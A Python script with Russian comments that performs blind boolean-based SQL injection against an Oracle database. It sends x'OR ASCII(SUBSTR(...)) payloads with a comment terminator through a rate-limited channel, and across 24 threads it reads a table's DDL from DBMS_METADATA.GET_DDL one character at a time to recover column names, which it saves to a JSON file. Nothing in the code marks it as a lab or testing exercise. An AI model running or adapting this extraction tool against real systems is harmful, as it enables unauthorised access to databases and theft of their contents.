"""Имена колонок по известным границам в DDL.

Полный текст DDL читать дорого: каждая позиция — это десятки проб по коду
символа, а канал отдаёт около полутора проб в секунду. Имена колонок нужны
точечно, поэтому читаются только участки между кавычками, границы которых
найдены сканером кавычек.

    python3 tab_ddl_spans.py REESTRFL_RN 76 81 123 127 145 150 170 182
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from src_row import truth  # noqa: E402

inventory.GATE.rate = 400.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100

# Имя колонки — заглавные буквы, цифры и подчёркивание; тип колонки в DDL
# добавляет пробелы и скобки, поэтому набор кодов шире.
CODES = (list(range(65, 91)) + list(range(48, 58)) + [95, 32, 40, 41, 44, 46,
         9, 10, 13, 59, 45, 42, 47, 58, 60, 61, 62, 33, 34, 37, 38, 39, 43,
         91, 92, 93, 94, 96, 123, 124, 125, 126] + list(range(97, 123)))


def payload(cond):
    return PREFIX + cond + SUFFIX


def ddl_inner(table):
    return "(SELECT DBMS_METADATA.GET_DDL('TABLE','%s') FROM DUAL)" % table


def char_at(inner, pos, tries=2):
    for _ in range(tries):
        for code in CODES:
            cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (inner, pos, code)
            if len(payload(cond)) > LIMIT:
                return pos, None
            inventory.GATE.wait()
            try:
                if truth(cond, attempts=1, timeout=10):
                    return pos, code
            except Exception:  # noqa: BLE001 — сеть отвечает по-разному
                continue
    return pos, None


def read_span(inner, first, last, workers=24):
    def one(pos):
        return char_at(inner, pos)

    out = {}
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for pos, code in pool.map(one, range(first + 1, last)):
            out[pos] = code
    word = ''.join(chr(out[p]) if out.get(p) is not None else '?'
                   for p in range(first + 1, last))
    return word


def main():
    table = sys.argv[1]
    bounds = [int(x) for x in sys.argv[2:]]
    inner = ddl_inner(table)

    names = []
    for first, last in zip(bounds[::2], bounds[1::2]):
        word = read_span(inner, first, last)
        names.append(word)
        print('%4d..%-4d %r' % (first, last, word), flush=True)

    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..',
                        'data', 'grp', 'tab_ddl_names.json')
    os.makedirs(os.path.dirname(path), exist_ok=True)
    store = {}
    if os.path.exists(path):
        try:
            with open(path, encoding='utf-8') as fh:
                store = json.load(fh)
        except ValueError:
            store = {}
    entry = store.get(table) or {'table': table, 'quotes': [], 'identifiers': []}
    entry['generatedAt'] = time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())
    spans = entry.get('spans') or {}
    for (first, last), word in zip(zip(bounds[::2], bounds[1::2]), names):
        spans['%d-%d' % (first, last)] = word
    entry['spans'] = spans
    entry['identifiers'] = [w for w in spans.values() if '?' not in w]
    store[table] = entry
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(store, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
